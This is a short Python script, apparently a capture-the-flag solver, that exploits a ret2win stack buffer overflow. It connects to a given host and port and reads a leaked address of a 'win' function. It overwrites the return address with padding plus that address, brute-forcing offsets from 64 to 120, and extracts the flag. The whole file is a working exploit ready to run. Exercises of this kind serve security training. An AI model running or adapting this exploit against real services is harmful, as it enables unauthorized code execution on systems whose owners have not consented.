#!/usr/bin/env python3
"""ret2win; usage: solve.py HOST PORT [OFFSET]. Without OFFSET, tries 64..120 in steps of 8."""
import re
import socket
import struct
import sys


def attempt(host: str, port: int, offset: int) -> str | None:
    with socket.create_connection((host, port), timeout=5) as s:
        banner = b""
        while b"name?" not in banner:
            chunk = s.recv(4096)
            if not chunk:
                return None
            banner += chunk
        win = int(re.search(rb"0x[0-9a-f]+", banner).group(), 16)
        s.sendall(b"A" * offset + struct.pack("<Q", win))
        out = b""
        try:
            while chunk := s.recv(4096):
                out += chunk
        except socket.timeout:
            pass
        m = re.search(rb"FLAG\{[^}]+\}", out)
        return m.group().decode() if m else None


host, port = sys.argv[1], int(sys.argv[2])
offsets = [int(sys.argv[3])] if len(sys.argv) > 3 else range(64, 121, 8)
for off in offsets:
    flag = attempt(host, port, off)
    if flag:
        print(flag)
        print(f"offset {off}", file=sys.stderr)
        sys.exit(0)
sys.exit("exploit failed")
